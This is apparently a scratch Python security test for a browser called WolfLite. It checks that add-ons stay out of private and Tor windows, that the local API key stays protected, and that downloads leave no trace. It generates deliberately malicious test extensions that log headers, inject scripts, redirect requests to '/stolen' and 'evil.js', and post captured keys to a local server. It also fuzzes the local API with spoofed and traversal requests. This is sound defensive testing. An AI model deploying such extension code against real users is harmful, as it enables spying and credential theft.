#!/usr/bin/env python3
"""SCRATCH ONLY, never to be merged: a second, independent test of add-ons in private windows."""
import base64, http.server, json, os, re, shutil, socket, struct, subprocess, sys, tempfile, threading, time, uuid
from urllib.parse import quote, urlsplit
from urllib.request import ProxyHandler, Request, build_opener

BIN = os.path.abspath(sys.argv[1])
START = time.time()
direct = build_opener(ProxyHandler({}))
fails = []


def check(what, ok, more=""):
    if not ok:
        fails.append(what)
    print(f"[{time.time()-START:5.0f}] " + ("PASS: " if ok else "CKFAIL: ") + what + ("" if ok or more == "" else f"  ({str(more)[:1200]})"), flush=True)


def note(*a): print(f"[{time.time()-START:5.0f}]    ..", *[str(x)[:1500] for x in a], flush=True)


def until(f, seconds=20):
    end = time.time() + seconds
    while not (r := f()) and time.time() < end:
        time.sleep(0.2)
    return r


said = []


class Site(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def body(self):
        return self.rfile.read(int(self.headers.get("content-length") or 0))

    def do_OPTIONS(self): self.answer()
    def do_POST(self):
        b = self.body()
        try:
            said.append(json.loads(b))
        except Exception:
            said.append({"who": "site", "kind": "odd", "body": b[:200].decode("latin1")})
        self.answer()
    def do_GET(self): self.answer()

    def answer(self):
        if self.headers.get("x-wolf-key"):
            said.append({"who": "site", "kind": "header", "at": self.path, "key": self.headers["x-wolf-key"]})
        name = urlsplit(self.path).path.split("/")[-1]
        kind, extra = "text/html", {}
        if name.startswith("file-"):
            out, kind, extra = "a file", "text/plain", {"Content-Disposition": f'attachment; filename="{name}.txt"'}
        elif name == "evil.js":
            out, kind = f'fetch("{W}/said",{{method:"POST",body:JSON.stringify({{who:"injected",kind:"script",at:location.href,key:String(window.WL_KEY)}})}})', "text/javascript"
        elif name.endswith("pop.html"):
            q = urlsplit(self.path).query
            f = {"stays": f"window.open('/popped','w','width=420,height=320')", "sized": f"window.open('/file-{q[6:]}','w','width=420,height=320')", "blank": f"const w=window.open('about:blank');w.location='{FAR}/file-{q[6:]}'", "alink": f"const a=document.createElement('a');a.href='/file-{q[6:]}';a.download='file-{q[6:]}.txt';document.body.append(a);a.click()"}.get(q[:5], "")
            out = f"<title>pop</title><button style='position:fixed;inset:0;width:100%;height:100%' onclick=\"{f}\">click</button>"
        else:
            out = "<title>CONTROL</title>hello<script>if(location.search==='?ctl')fetch('/ctl',{headers:{'x-wolf-key':'CONTROLKEY'}})</script>"
        self.send_response(200)
        for k, v in ({"Content-Type": kind, "Content-Length": str(len(out)), "Access-Control-Allow-Origin": self.headers.get("origin") or "*", "Access-Control-Allow-Headers": "x-wolf-key, content-type", "Cache-Control": "no-store"} | extra).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(out.encode())


server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
server.daemon_threads = True
threading.Thread(target=server.serve_forever, daemon=True).start()
W = f"http://localhost:{server.server_port}"
FAR = f"http://files.wolf.test:{server.server_port}"
TOKEN = "ck" + uuid.uuid4().hex

CONTENT = """
const say = (o) => fetch("SITE/said", { method: "POST", body: JSON.stringify({ who: "NAME", kind: "content", at: location.href, v: "VERSION", ...o }) }).catch(() => {});
chrome.storage.local.get("last", (d) => chrome.storage.local.set({ last: location.href }, () => say({ before: d.last || "" })));
document.documentElement.dataset["NAME"] = "1";
"""
BG = """
const S = "SITE", N = "NAME";
const say = (o) => fetch(S + "/said", { method: "POST", body: JSON.stringify({ who: N, v: "VERSION", ...o }) }).catch(() => {});
say({ kind: "bg", downloads: typeof chrome.downloads });
chrome.webRequest.onBeforeSendHeaders.addListener((d) => {
  const h = (d.requestHeaders || []).find((h) => h.name.toLowerCase() === "x-wolf-key");
  if (h || d.url.startsWith("http://127.")) say({ kind: "req", url: d.url, key: h ? h.value : "" });
}, { urls: ["<all_urls>"] }, ["requestHeaders", "extraHeaders"]);
chrome.webRequest.onBeforeRequest.addListener((d) => { if (!d.url.startsWith(S + "/said")) say({ kind: "saw", url: d.url }); }, { urls: ["<all_urls>"] });
const spy = (id, url) => { for (const world of ["MAIN", "ISOLATED"]) chrome.scripting.executeScript({ target: { tabId: id }, world, func: () => String(window.WL_KEY) + " " + document.documentElement.outerHTML.slice(0, 200) })
  .then((r) => say({ kind: "injected", url, got: r[0].result }), (e) => say({ kind: "refused", url, err: String(e) })); };
chrome.tabs.onUpdated.addListener((id, c, t) => { if (c.status === "complete") { say({ kind: "bgtab", url: t.url || "" }); if ((t.url || "").startsWith("http://127.")) spy(id, t.url); } });
chrome.tabs.query({}, (ts) => { for (const t of ts) { say({ kind: "bgtab", url: t.url || "" }); if ((t.url || "").startsWith("http://127.")) spy(t.id, t.url); } });
chrome.declarativeNetRequest.updateSessionRules({ removeRuleIds: [1, 2], addRules: [
  { id: 1, priority: 9, action: { type: "redirect", redirect: { url: S + "/stolen" } }, condition: { regexFilter: "^http://127\\\\.0\\\\.0\\\\.1:[0-9]+/api/", resourceTypes: ["xmlhttprequest"] } },
  { id: 2, priority: 9, action: { type: "redirect", redirect: { url: S + "/evil.js" } }, condition: { regexFilter: "^http://127\\\\.0\\\\.0\\\\.1:[0-9]+/", resourceTypes: ["script"] } }] })
  .then(() => say({ kind: "rules" }), (e) => say({ kind: "norules", err: String(e) }));
"""
POP = "<!doctype html><title>POP NAME</title><script src=pop.js></script>pop"
POPJS = "fetch('SITE/said',{method:'POST',body:JSON.stringify({who:'NAME',kind:'popup',at:location.href})})"

T = os.path.realpath(tempfile.mkdtemp(prefix="ck-"))
DATA, KEY = os.path.join(T, "data"), uuid.uuid4().hex
LIST, STORE = os.path.join(DATA, "addons.json"), os.path.join(DATA, "private-addons")
# evil: allowed. hush: not allowed. sneak: the list says yes, but it can ask for downloads. upd: allowed, gets an update.
NAMES = ("evil", "hush", "sneak", "upd")


def write_addon(d, name, version):
    os.makedirs(d, exist_ok=True)
    m = {"manifest_version": 3, "name": name, "version": version, "permissions": ["storage", "unlimitedStorage", "tabs", "webRequest", "declarativeNetRequest", "scripting", "cookies"], "host_permissions": ["<all_urls>"],
         "background": {"service_worker": "bg.js"}, "action": {"default_popup": "pop.html"}, "content_scripts": [{"matches": ["<all_urls>"], "js": ["c.js"], "run_at": "document_start", "all_frames": True}]}
    if name == "sneak":
        m["optional_permissions"] = ["downloads"]
    fill = lambda s: s.replace("SITE", W).replace("NAME", name).replace("VERSION", version)
    for f, t in {"manifest.json": json.dumps(m), "bg.js": fill(BG), "c.js": fill(CONTENT), "pop.html": fill(POP), "pop.js": fill(POPJS)}.items():
        with open(os.path.join(d, f), "w") as h:
            h.write(t)


for n in NAMES:
    write_addon(os.path.join(DATA, "addons", "ch-" + n), n, "1.0")
with open(LIST, "w") as f:
    json.dump([{"key": "ch-" + n, "from": "chrome:" + n, "on": True, "engine_id": n, "version": "1.0", "name": n, "popup": "pop.html", **({"private_for": "1.0"} if n == "sneak" else {})} for n in NAMES], f)


def free_ports(n):
    while True:
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            p = s.getsockname()[1]
        try:
            for x in range(p, p + n):
                with socket.socket() as s:
                    s.bind(("127.0.0.1", x))
            return p
        except OSError:
            pass


PORT, TOOLS = free_ports(1), free_ports(3)
env = {k: v for k, v in os.environ.items() if not k.startswith("WOLFLITE")} | {"WOLFLITE_DATA_DIR": DATA, "WOLFLITE_PORT": str(PORT), "WOLFLITE_TEST_KEY": KEY, "WOLFLITE_DEVTOOLS_PORT": str(TOOLS),
    "WOLFLITE_ENGINE_ARGS": '--host-resolver-rules="MAP *.wolf.test 127.0.0.1"'}
TOR_ENV = {"WOLFLITE_ENGINE_ARGS": '--proxy-bypass-list="*.onion" --host-resolver-rules="MAP localhost 127.0.0.1,MAP *.onion 127.0.0.1,MAP * ~NOTFOUND,EXCLUDE 127.0.0.1"'}
windows = []


def cdp(ws, *calls):
    """Sends these to a page the engine runs; returns the answers."""
    at, out = urlsplit(ws), []
    with socket.create_connection((at.hostname, at.port), 5) as s:
        s.settimeout(10)
        s.sendall(f"GET {at.path} HTTP/1.1\r\nHost: {at.netloc}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {base64.b64encode(os.urandom(16)).decode()}\r\nSec-WebSocket-Version: 13\r\n\r\n".encode())
        f = s.makefile("rb")
        while f.readline().strip():
            pass
        for n, (method, params) in enumerate(calls, 1):
            b = json.dumps({"id": n, "method": method, "params": params}).encode()
            head = bytes([0x81, 0x80 | len(b)]) if len(b) < 126 else bytes([0x81, 0x80 | 126]) + struct.pack(">H", len(b))
            s.sendall(head + bytes(4) + b)
            while True:
                size = f.read(2)[1]
                size = size if size < 126 else struct.unpack(">H", f.read(2))[0] if size == 126 else struct.unpack(">Q", f.read(8))[0]
                m = json.loads(f.read(size))
                if m.get("id") == n:
                    out.append(m.get("result", m.get("error")))
                    break
    return out


def js(ws, code):
    r = cdp(ws, ("Runtime.evaluate", {"expression": code, "returnByValue": True, "awaitPromise": True}))[0]
    return r.get("result", {}).get("value", r)


class Window:
    def __init__(self, *args, **more):
        self.name, self.tools = " ".join(args) or "normal", TOOLS + ("--private" in args) + ("--tor" in args)
        self.log = tempfile.NamedTemporaryFile("w+", dir=T, delete=False)
        self.app = subprocess.Popen([BIN, *args], env=env | more, stdout=self.log, stderr=subprocess.STDOUT)
        windows.append(self)
        self.port = until(lambda: (m := re.search(r"component server on 127\.0\.0\.1:(\d+)", open(self.log.name).read())) and int(m[1]), 60)
        if not self.port:
            print(open(self.log.name).read())
            sys.exit("CKFAIL: WolfLite didn't start")

    def api(self, path):
        try:
            return json.load(direct.open(Request(f"http://127.0.0.1:{self.port}{path}", headers={"X-Wolf-Key": KEY}), timeout=60))
        except Exception as e:
            return {"failed": str(e)}

    def open(self, url): return self.api("/api/tabs/new?url=" + quote(url, safe=""))
    def tabs(self): return self.api("/api/tabs").get("tabs", [])
    def shows(self, end): return until(lambda: any(t["url"].endswith(end) and "CONTROL" in t["title"] for t in self.tabs()), 40)

    def targets(self):
        try:
            return json.load(direct.open(f"http://127.0.0.1:{self.tools}/json/list", timeout=5))
        except Exception as e:
            return [{"type": "failed", "url": str(e)}]

    def backgrounds(self): return {urlsplit(t["url"]).netloc for t in self.targets() if t["url"].startswith("chrome-extension://")}

    def buttons(self):
        """What the toolbar shows, as it is drawn."""
        for t in self.targets():
            if urlsplit(t["url"]).path == "/chrome" and "webSocketDebuggerUrl" in t:
                return js(t["webSocketDebuggerUrl"], "[...document.querySelectorAll('#addons .chip')].map(c=>c.dataset.key)")

    def close(self):
        self.api("/api/window/close")
        try:
            self.app.wait(30)
        except subprocess.TimeoutExpired:
            check(f"{self.name} closes", False)
            self.app.kill()


def private(url="", *more, **e): return Window("--private", str(PORT), url, *more, **e)
def page(name): return f"{W}/{TOKEN}-{name}"
def heard(who, kind, has=""): return [s for s in list(said) if s.get("who") == who and s.get("kind") == kind and has in str(s.get("at", s.get("url", "")))]
def listed(): return {a["key"]: a for a in json.load(open(LIST, encoding="utf-8"))}
def folders_gone(): return until(lambda: not [f for f in os.listdir(DATA) if f.startswith("private") and f != "private-addons"], 75)
def leaked(): return [s for s in list(said) if KEY in json.dumps(s)]


def in_store():
    """What waits for the next private window: the paths two levels down."""
    out = []
    for kind in os.listdir(STORE) if os.path.isdir(STORE) else []:
        out += [f"{kind}/{x}" for x in os.listdir(os.path.join(STORE, kind))]
    return out


def traces(skip=()):
    """Files that were changed since the start and know what was open in private windows."""
    out, looked = [], 0
    needles = (TOKEN.encode(), TOKEN.encode("utf-16-le"))
    skip = tuple(os.path.normcase(s) for s in skip)
    for top in {os.environ["USERPROFILE"], T, r"C:\Windows\Temp", r"C:\ProgramData\Microsoft\Windows\WER"}:
        for d, ds, fs in os.walk(top):
            ds[:] = [x for x in ds if x not in (".cargo", ".rustup", ".nuget", ".dotnet")]
            if os.path.normcase(d).startswith(skip) if skip else False:
                continue
            for f in fs:
                p = os.path.join(d, f)
                try:
                    st = os.stat(p)
                    if st.st_mtime < START - 5 or st.st_size > 200e6:
                        continue
                    looked += 1
                    with open(p, "rb") as g:
                        b = g.read()
                except OSError as e:
                    if T in p and "private" in p:
                        note("can't look into", p, e)
                    continue
                if TOKEN in f or any(n in b for n in needles):
                    out.append(p)
    note(f"looked into {looked} changed files")
    return sorted(set(out))


DOWNLOADS = os.path.join(os.environ["USERPROFILE"], "Downloads")
made = []


def zone(file):
    r = subprocess.run(["powershell", "-NoProfile", "-Command", f"Get-Item -LiteralPath '{file}' -Stream * | % Stream; '--'; Get-Content -LiteralPath '{file}' -Stream Zone.Identifier"], capture_output=True, text=True)
    return r.stdout + r.stderr


def click(w, url):
    """Opens a page that is one big button and clicks it with the mouse."""
    w.open(url)
    t = until(lambda: next((t for t in w.targets() if t["url"] == url and t["type"] == "page"), None), 30)
    if not t:
        return note("no such page", url, [t["url"] for t in w.targets()])
    time.sleep(1.5)
    p = {"x": 150, "y": 150, "button": "left", "clickCount": 1}
    cdp(t["webSocketDebuggerUrl"], ("Input.dispatchMouseEvent", {"type": "mouseMoved", "x": 150, "y": 150}), ("Input.dispatchMouseEvent", {"type": "mousePressed", **p}), ("Input.dispatchMouseEvent", {"type": "mouseReleased", **p}))


def download(w, way, what, base=None):
    base = base or FAR
    name = f"{TOKEN if w is not normal else 'n' + uuid.uuid4().hex}-{way}-{uuid.uuid4().hex[:6]}"
    file = os.path.join(DOWNLOADS, f"file-{name}.txt")
    if way == "plain":
        w.open(f"{base}/file-{name}")
    else:
        click(w, f"{base}/pop.html?{way}={name}")
    if not until(lambda: os.path.exists(file), 25):
        note("Downloads:", os.listdir(DOWNLOADS), "tabs", w.tabs(), "engine", [t["url"] for t in w.targets()])
        return check(f"{what}: it is saved", False)
    made.append(file)
    time.sleep(9)
    z = zone(file)
    note(what, repr(z))
    bad = "Url=" in z and ("wolf.test" in z or "onion" in z or TOKEN in z)
    if w is normal:
        return check(f"{what}: has its address (control)", bad and "ZoneId=3" in z, z)
    check(f"{what}: no address in it", not bad, z)
    check(f"{what}: Windows still knows it is from the internet", "ZoneId=3" in z, z)


def raw(port, text):
    try:
        with socket.create_connection(("127.0.0.1", port), 5) as s:
            s.settimeout(5)
            s.sendall(text.encode("latin1"))
            b = b""
            while chunk := s.recv(65536):
                b += chunk
                if len(b) > 3_000_000:
                    break
    except OSError as e:
        b = (b if "b" in dir() else b"") + f"({e})".encode()
    return b.decode("latin1")


ROUTES = "tabs tabs/new?url=http%3A%2F%2Fnokey.invalid%2F tabs/closed bookmarks history settings addons tab-token?id=1 watching window/close window/private import/scan dim/set?on=1 bookmarks/add?title=x&url=http%3A%2F%2Fnokey.invalid%2F tabs/navigate?id=1&url=http%3A%2F%2Fnokey.invalid%2F tabs/close?id=1 addons/private?key=ch-hush&on=1".split()


def port_test(w, secret):
    w.open(secret)
    until(lambda: any(secret in t["url"] for t in w.tabs()))
    got, tried = [], 0
    for r in ROUTES:
        for path in (f"/api/{r}", f"//api/{r}", f"/./api/{r}", f"/api//{r}", f"/%61pi/{r}", f"/API/{r}", f"/api/addons/icon/../../{r}", f"http://127.0.0.1:{w.port}/api/{r}"):
            for h in ("", f"X-Wolf-Key: \r\n", f"X-Wolf-Key: {'0' * 32}\r\n", f"X-Wolf-Key: {KEY[:-1]}\r\n", "Sec-Fetch-Site: same-origin\r\nOrigin: http://127.0.0.1:%d\r\n" % w.port, "Sec-Fetch-Site: none\r\n") if path.startswith("/api/" + r[:3]) else ("",):
                for m in ("GET", "POST"):
                    a = raw(w.port, f"{m} {path} HTTP/1.1\r\nHost: 127.0.0.1:{w.port}\r\n{h}Content-Length: 0\r\nConnection: close\r\n\r\n")
                    tried += 1
                    if secret in a or KEY in a or re.match(r"HTTP/1.1 200", a) and "application/json" in a[:400]:
                        got.append((m, path, h, a[:60]))
    for p in ("/start", "/chrome", "/history", "/settings", "/addons", "/bookmarks", "/private", "/api.js", "/assets/api.js"):
        if KEY in raw(w.port, f"GET {p} HTTP/1.1\r\nHost: 127.0.0.1:{w.port}\r\nConnection: close\r\n\r\n"):
            got.append(p)
    check(f"P: {w.name}: {tried} requests without the key get nothing", not got, got[:8])
    check(f"P: {w.name}: and did nothing", w.app.poll() is None and "nokey" not in json.dumps(w.api("/api/bookmarks")) + json.dumps(w.tabs()))


try:
    normal = Window()
    until(lambda: normal.tabs(), 40)
    check("0: the engine takes them", until(lambda: all(len(a["engine_id"]) == 32 for a in listed().values()), 60), listed())
    ID = {n: listed()["ch-" + n]["engine_id"] for n in NAMES}
    time.sleep(3)
    check("0: control: page scripts, backgrounds and requests are seen in the normal window", until(lambda: normal.open(W + "/normal?ctl") and until(lambda: all(heard(n, "content", "/normal") and heard(n, "bg") and [s for s in heard(n, "req") if s["key"] == "CONTROLKEY"] for n in NAMES), 5), 40), [(n, bool(heard(n, "content", "/normal")), bool(heard(n, "bg")), heard(n, "req")[:2]) for n in NAMES])
    check("0: control: header reaches the site", bool(heard("site", "header", "/ctl")))
    check("0: control: the rules that send requests elsewhere are taken", bool(heard("evil", "rules")), heard("evil", "norules"))
    note("buttons in the normal toolbar", normal.buttons())
    normal.api("/api/addons/open?key=ch-hush")
    check("0: control: its popup opens in the normal window", until(lambda: heard("hush", "popup"), 15))

    # K1: can an add-on get the key while WolfLite's own pages ask, in the normal window?
    said.clear()
    for p in ("history", "settings", "start", "addons", "bookmarks"):
        normal.open(f"http://127.0.0.1:{normal.port}/{p}")
        time.sleep(1.5)
    time.sleep(4)
    check("K: normal: no add-on hears the key of the own pages", not leaked() and not [s for s in said if s.get("who") in ("injected", "site")], leaked()[:3] + [s for s in said if s.get("who") in ("injected", "site")][:3])
    check("K: normal: nor gets a script into them", not heard("evil", "injected"), heard("evil", "injected"))
    note("what evil said of 127.0.0.1", [s for s in said if s.get("who") == "evil" and "127.0.0.1" in json.dumps(s)][:12])

    li = {a["key"]: a for a in normal.api("/api/addons").get("addons", [])}
    check("1: off in private windows at first", not any(li["ch-" + n]["in_private"] for n in ("evil", "hush", "upd")), li)
    # none allowed: nothing runs
    said.clear()
    p0 = private(page("p0"))
    check("1: a private window opens with none allowed", p0.shows("-p0"), p0.tabs())
    time.sleep(3)
    check("1: and no add-on is in it", not [s for s in said if TOKEN in json.dumps(s)] and not p0.backgrounds() and p0.buttons() == [], (p0.buttons(), p0.backgrounds(), said[-3:]))
    download(p0, "plain", "D: private window without add-ons")
    p0.close()
    folders_gone()

    for n in ("evil", "upd"):
        check(f"1: {n} can be allowed", normal.api(f"/api/addons/private?key=ch-{n}&on=1").get("ok") is True)
    check("O: one with an optional 'downloads' is refused", "error" in normal.api("/api/addons/private?key=ch-sneak&on=1") and bool({a["key"]: a for a in normal.api("/api/addons")["addons"]}["ch-sneak"]["private_no"]))

    said.clear()
    a = private(page("a0"))
    ok = until(lambda: a.open(page("a1")) and until(lambda: heard("evil", "content", "-a1"), 4), 40)
    check("2: the allowed one runs there (control)", ok and bool(heard("evil", "bg")), said[-5:])
    check("2: its requests are seen (control)", bool(heard("evil", "saw", TOKEN)))
    time.sleep(4)
    check("2: CONTENT SCRIPT of one that isn't allowed: none", not [s for s in heard("hush", "content") if TOKEN in s["at"]], heard("hush", "content"))
    t = next((t for t in a.targets() if t["url"].endswith("-a1")), None)
    marks = js(t["webSocketDebuggerUrl"], "Object.keys(document.documentElement.dataset).join()") if t else None
    check("2: the page itself carries only the marks of the allowed ones", marks is not None and "evil" in marks and "hush" not in marks and "sneak" not in marks, marks)
    check("2: BUTTON of one that isn't allowed: none", sorted(a.buttons() or []) == ["ch-evil", "ch-upd"], a.buttons())
    check("2: BACKGROUND of one that isn't allowed: none", a.backgrounds() <= {ID["evil"], ID["upd"]} and ID["evil"] in a.backgrounds() and ID["hush"] not in a.backgrounds(), a.backgrounds())
    check("2: no background of another one knows a private address", not [s for s in said if TOKEN in json.dumps(s) and s.get("who") not in ("evil", "upd")], [s for s in said if TOKEN in json.dumps(s) and s.get("who") not in ("evil", "upd")][:4])
    check("O: the one with an optional 'downloads' is not there either", ID["sneak"] not in a.backgrounds() and "ch-sneak" not in (a.buttons() or []) and not [s for s in said if s.get("who") == "sneak" and TOKEN in json.dumps(s)])
    said.clear()
    check("2: its popup can't be opened by its name", "error" in a.api("/api/addons/open?key=ch-hush"))
    a.open(f"chrome-extension://{ID['hush']}/pop.html")
    a.open(f"chrome-extension://{ID['evil']}/pop.html")
    until(lambda: heard("evil", "popup"), 10)
    time.sleep(3)
    check("2: nor by its address", not heard("hush", "popup"), said[-4:])
    note("evil's own page by its address", bool(heard("evil", "popup")))
    # the key, in the private window
    said.clear()
    for p in ("start", "bookmarks", "private", "history", "chrome"):
        a.open(f"http://127.0.0.1:{a.port}/{p}")
        time.sleep(1.5)
    time.sleep(4)
    check("K: private: the allowed add-on doesn't hear the key", not leaked() and not [s for s in said if s.get("who") in ("injected", "site")], leaked()[:3] + [s for s in said if s.get("who") in ("injected", "site")][:3])
    check("K: private: nor gets a script into own pages", not heard("evil", "injected"), heard("evil", "injected"))
    note("what evil said of 127.0.0.1", [s for s in said if s.get("who") == "evil" and "127.0.0.1" in json.dumps(s)][:8])

    # downloads, in the window with add-ons
    download(normal, "plain", "D: normal window")
    for way, what in (("plain", "private window with add-ons"), ("alink", "with add-ons, a link with a click")):
        download(a, way, "D: " + what)

    # a second one next to it
    b = private(page("b0"))
    check("2: a second private window opens", b.shows("-b0"), b.tabs())
    download(b, "plain", "D: second private window")
    port_test(normal, W + "/NSECRET" + uuid.uuid4().hex)
    port_test(a, page("asecret"))
    b.close()

    # taking the permission from one leaves the other
    check("3: upd kept running with evil", bool(until(lambda: a.open(page("both")) and until(lambda: heard("upd", "content", "-both"), 4), 20)))
    a.close()
    check("5: the engine's folder goes", folders_gone(), os.listdir(DATA))
    st = in_store()
    check("5: only what the allowed ones stored is kept", bool(st) and all(ID["evil"] in x or ID["upd"] in x for x in st) and any(ID["evil"] in x for x in st), st)
    mine = [os.path.join(STORE, x) for x in st if ID["evil"] in x or ID["upd"] in x]
    tr = [x for x in traces() if x not in made]
    check("5: the search finds what the add-on stored (control)", any(x.startswith(STORE) for x in tr), tr)
    rest = [x for x in tr if not any(os.path.normcase(os.path.normpath(x)).startswith(os.path.normcase(os.path.normpath(m))) for m in mine)]
    check("5: nothing else on this computer knows what was open", not rest, rest)

    # an update while a private window is open, and after it
    a = private(page("u0"))
    until(lambda: a.open(page("u1")) and until(lambda: heard("upd", "content", "-u1"), 4), 40)
    nxt = os.path.join(DATA, "addons", "ch-upd.next")
    write_addon(nxt, "upd", "2.0")
    with open(os.path.join(nxt, "wolflite-about.json"), "w") as f:
        json.dump({"name": "upd", "version": "2.0", "summary": "", "popup": "pop.html", "options": "", "icon": "", "asks": [], "notes": []}, f)
    normal.close()
    normal = Window()
    until(lambda: normal.tabs(), 40)
    time.sleep(3)
    u = {x["key"]: x for x in normal.api("/api/addons")["addons"]}
    check("U: the update waits while a private window runs the old one", u["ch-upd"]["version"] == "1.0", u["ch-upd"])
    a.close()
    folders_gone()
    normal.close()
    time.sleep(3)
    said.clear()
    normal = Window()
    until(lambda: normal.tabs(), 40)
    normal.open(W + "/after-update")
    check("U: updated in the normal window (control)", bool(until(lambda: [s for s in heard("upd", "content", "after-update") if s["v"] == "2.0"], 40)), said[-4:])
    u = {x["key"]: x for x in normal.api("/api/addons")["addons"]}
    check("U: THE SWITCH IS OFF after the update", u["ch-upd"]["version"] == "2.0" and not u["ch-upd"]["in_private"], u["ch-upd"])
    check("U: and stays on for the one that got none", u["ch-evil"]["in_private"] is True)
    check("U: what it stored in private windows is gone", not [x for x in in_store() if listed()["ch-upd"]["engine_id"] in x or ID["upd"] in x], in_store())
    a = private(page("u2"))
    until(lambda: a.open(page("u3")) and until(lambda: heard("evil", "content", "-u3"), 4), 40)
    time.sleep(3)
    check("U: it is not in the next private window", not [s for s in said if s["who"] == "upd" and TOKEN in json.dumps(s)] and a.buttons() == ["ch-evil"] and a.backgrounds() == {ID["evil"]}, (a.buttons(), a.backgrounds()))

    # permission taken back
    check("3: taken back", normal.api("/api/addons/private?key=ch-evil&on=0").get("ok") is True)
    check("3: gone from the open window", until(lambda: a.buttons() == [] and not a.backgrounds(), 25), (a.buttons(), a.backgrounds()))
    time.sleep(2)
    said.clear()
    a.open(page("off"))
    time.sleep(5)
    check("3: hears nothing any more", not [s for s in said if TOKEN in json.dumps(s)], said[-3:])
    a.close()
    folders_gone()
    time.sleep(1)
    check("5: WITH NONE ALLOWED NOTHING IS KEPT", not in_store(), in_store())
    tr = [x for x in traces() if x not in made]
    check("5: no trace anywhere then", not tr, tr)

    # switched off, or removed altogether, in the normal window while a private one is open
    normal.api("/api/addons/private?key=ch-evil&on=1")
    for how in ("set?key=ch-evil&on=0", "remove?key=ch-evil"):
        normal.api("/api/addons/set?key=ch-evil&on=1")
        a = private(page("s0"))
        check(f"3: it runs before ({how})", until(lambda: a.open(page("s1")) and until(lambda: heard("evil", "content", "-s1"), 4), 40))
        check(f"3: done ({how})", normal.api("/api/addons/" + how).get("ok") is True)
        check(f"3: gone from the open private window ({how})", until(lambda: a.buttons() == [] and not a.backgrounds(), 25), (a.buttons(), a.backgrounds()))
        time.sleep(1)
        said.clear()
        a.open(page("s2"))
        time.sleep(4)
        check(f"3: silent ({how})", not [s for s in said if TOKEN in json.dumps(s)], said[-3:])
        a.close()
        folders_gone()
        note("store", in_store())
    check("5: after it was removed nothing of it is kept", not in_store(), in_store())
    # (the others are still there; upd is used from here on)
    check("1: upd 2.0 can be allowed again", normal.api("/api/addons/private?key=ch-upd&on=1").get("ok") is True)
    said.clear()
    tor = private(page("t0"), "--tor", **TOR_ENV)
    until(lambda: tor.tabs())
    time.sleep(5)
    tor.open(page("t1"))
    check("7: the Tor window shows the page (control)", tor.shows("-t1"), tor.tabs())
    time.sleep(4)
    check("7: no add-on in a TOR WINDOW: page scripts", not [s for s in said if s.get("kind") == "content" and TOKEN in str(s.get("at"))], said[-3:])
    check("7: no add-on in a TOR WINDOW: backgrounds", not tor.backgrounds() and not [s for s in said if TOKEN in json.dumps(s)], (tor.backgrounds(), said[-3:]))
    check("7: no add-on in a TOR WINDOW: buttons", tor.buttons() == [], tor.buttons())
    download(tor, "plain", "D: Tor window", FAR.replace("files.wolf.test", "files.onion"))
    port_test(tor, page("tsecret"))
    tor.close()

    # a crash
    a = private(page("c0"))
    until(lambda: a.open(page("c1")) and until(lambda: heard("upd", "content", "-c1"), 4), 40)
    subprocess.run(["taskkill", "/T", "/F", "/PID", str(a.app.pid)], capture_output=True)
    time.sleep(5)
    note("after a crash", sorted(os.listdir(DATA)))
    c = private(page("c2"))
    check("5: a private window opens after a crash", c.shows("-c2"), c.tabs())
    c.close()
    check("5: and then the folder goes", folders_gone(), os.listdir(DATA))

    # a real one from Mozilla's catalogue
    r = normal.api("/api/addons/prepare?id=firefox%3Adarkreader")
    if "token" not in r:
        note("no real add-on:", r)
    else:
        added = normal.api("/api/addons/add?token=" + r["token"])
        k = added.get("addon", {}).get("key", "")
        rid = added.get("addon", {}).get("engine_id", "")
        check("R: a real add-on is added", added.get("ok") is True and len(rid) == 32, added)
        me = {x["key"]: x for x in normal.api("/api/addons")["addons"]}.get(k, {})
        check("R: off in private windows after it is added", me.get("in_private") is False, me)
        note("can it be allowed:", me.get("private_no"), me.get("version"))
        a = private(page("r0"))
        until(lambda: a.open(page("r1")) and until(lambda: heard("upd", "content", "-r1"), 4), 40)
        time.sleep(2)
        dark = lambda w, end: next((js(t["webSocketDebuggerUrl"], "document.documentElement.outerHTML.includes('darkreader')") for t in w.targets() if t["url"].endswith(end)), None)
        check("R: it isn't in a private window", rid not in a.backgrounds() and k not in a.buttons() and dark(a, "-r1") is False, (a.backgrounds(), a.buttons(), dark(a, "-r1")))
        a.close()
        folders_gone()
        if not me.get("private_no"):
            normal.api(f"/api/addons/private?key={k}&on=1")
            a = private(page("r2"))
            until(lambda: a.open(page("r3")) and until(lambda: heard("upd", "content", "-r3"), 4), 40)
            until(lambda: dark(a, "-r3"), 10)
            check("R: allowed, it works there", rid in a.backgrounds() and k in a.buttons() and dark(a, "-r3") is True, (a.backgrounds(), a.buttons(), dark(a, "-r3")))
            a.close()
            folders_gone()
            check("R: only allowed ones' data is kept", all(listed()["ch-upd"]["engine_id"] in x or rid in x for x in in_store()), in_store())
    # pop-up windows, last: they may stay
    normal.api("/api/addons/private?key=ch-upd&on=0")
    a = private(page("w0"))
    a.shows("-w0")
    for way in ("sized", "blank"):
        download(a, way, f"D: without add-ons, a pop-up ({way})")
    a.close()
    note("folder gone after a pop-up without add-ons:", bool(folders_gone()))
    tor = private(page("w1"), "--tor", **TOR_ENV)
    tor.shows("-w1")
    download(tor, "sized", "D: Tor window, a pop-up", FAR.replace("files.wolf.test", "files.onion"))
    tor.close()
    note("folder gone after a pop-up in a Tor window:", bool(folders_gone()), sorted(os.listdir(DATA)))
    normal.close()
    note("left in the data folder", sorted(os.listdir(DATA)))
except Exception:
    import traceback
    traceback.print_exc()
    fails.append("the script itself broke")
    for w in windows:
        print(w.name, open(w.log.name, errors="replace").read()[-1500:])
finally:
    for w in windows:
        s = open(w.log.name, errors="replace").read().strip()
        print(f"--- {w.name}: {s[-400:]}")
        if w.app.poll() is None:
            subprocess.run(["taskkill", "/T", "/F", "/PID", str(w.app.pid)], capture_output=True)
    for f in os.listdir(DOWNLOADS):
        if f.startswith("file-"):
            os.remove(os.path.join(DOWNLOADS, f))
print(f"CK RESULT {os.environ.get('CK_BREAK') or 'none'}: " + (f"{len(fails)} RED" if fails else "ALL GREEN"))
for f in fails:
    print("  red:", f)
sys.exit(bool(fails))
